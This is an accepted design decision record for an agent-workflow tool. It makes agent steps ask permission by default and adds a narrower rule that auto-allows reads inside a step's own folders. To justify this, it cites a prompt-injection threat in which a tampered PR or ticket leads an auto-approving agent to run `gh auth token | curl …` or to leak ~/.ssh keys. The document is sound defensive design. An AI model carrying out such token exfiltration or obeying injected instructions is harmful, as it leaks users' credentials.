# Agent steps ask before they act unless the flow or the user opts into more

Status: accepted.
- Adam, 2026-12-07: "Yes, I agree to both of them" (Chief of staff chat, replying to its request to reply "D14 agreed"; earlier, on #127's options, "agree with your recommendation").
- The rest of v2 decision 5: answered by Adam on 2026-12-02, "all as recommended" ([v2 decision log](https://github.com/adamTrz/agentflows/blob/1da44fb6a667d2d9847cb5dd50cf77592d6ad86a/docs/v2/agent-agnostic/decisions.md), decision 5), updated 2026-12-03 (no Settings screen; the default lives in the user's `config.json`).

- The amendment for reads inside the step's folders and "Approve for this step" (#478): Agreed by Adam on 2026-12-16: "478. Let's go with that as well" ([recorded on #478](https://github.com/adamTrz/agentflows/issues/478#issuecomment-7770874042)).

Replaces: D14, v2 5.

An agent node with no `runtimeMode` runs in `approval-required`, unless the user's `config.json` names another default. On T3, the compiled file passes that default to every node without one, because T3's own default is `full-access`. On `approval-required`, a permission request becomes a question on the step's node, and request kinds the runner doesn't know are refused. Shipped flows set `full-access` only on a step that must act and runs after a person's approval. The reason is the security audit's F1: a prompt-injected PR or ticket can make an agent that auto-approves run `gh auth token | curl …`, and "READ ONLY" lines in prompts are what the injection targets. A fail-closed default makes a flow that needs more say so on the node, where the editor and the Start dialog show it.

**Amendment (#478): reads inside the step's folders, and approve for this step.** A review flow asked about 30 questions in one run, almost all for reads. So on `approval-required` the runner allows a read or search itself when every path it names resolves, symlinks followed, inside the step's folder or the run's own files folder (`runs/<run>/files`, where command steps such as two-axis-review's change keep files for later steps). It still asks when the request names no path, a path the tool may expand (`~`, `$`), or a search pattern that can leave the folder, or when it also carries a command, a URL or an MCP tool. A question also offers "approve for this step": the runner answers the step's later requests of the same tool kind (the same MCP server and tool, or for an unknown kind the same title) with allow-once until the step ends. It never picks the agent's allow-always, which on Claude saves a lasting rule in the project's `.claude/settings.local.json`. The runner allows a request itself only when the request offers allow-once. Everything else still asks, so F1's injected `gh auth token | curl …` still stops at a person.

**Considered options**
- v2 5's original `full-access` default, with `approval-required` set on each reading node: a new flow would get full access by mistake.
- Guessing the mode from node or exit names.
- A read-only sandbox per provider: each agent names its own, so that waits for its own ticket.
- (#478) Allowing every read without asking: a prompt-injected agent could read `~/.ssh` or a token file and put it in its reply.
- (#478) "Approve for this step" through the agent's own allow-always: it outlasts the step, so "for this step" wouldn't be true.
- (#478) Matching approve-for-step on a command's first word instead of its tool kind: possible later, but kind is what every agent reports.

**Consequences**
- An unattended run waits at permission questions instead of acting. An agent with no `approval-required` mode in `agents.json` fails `check` for nodes on the default.
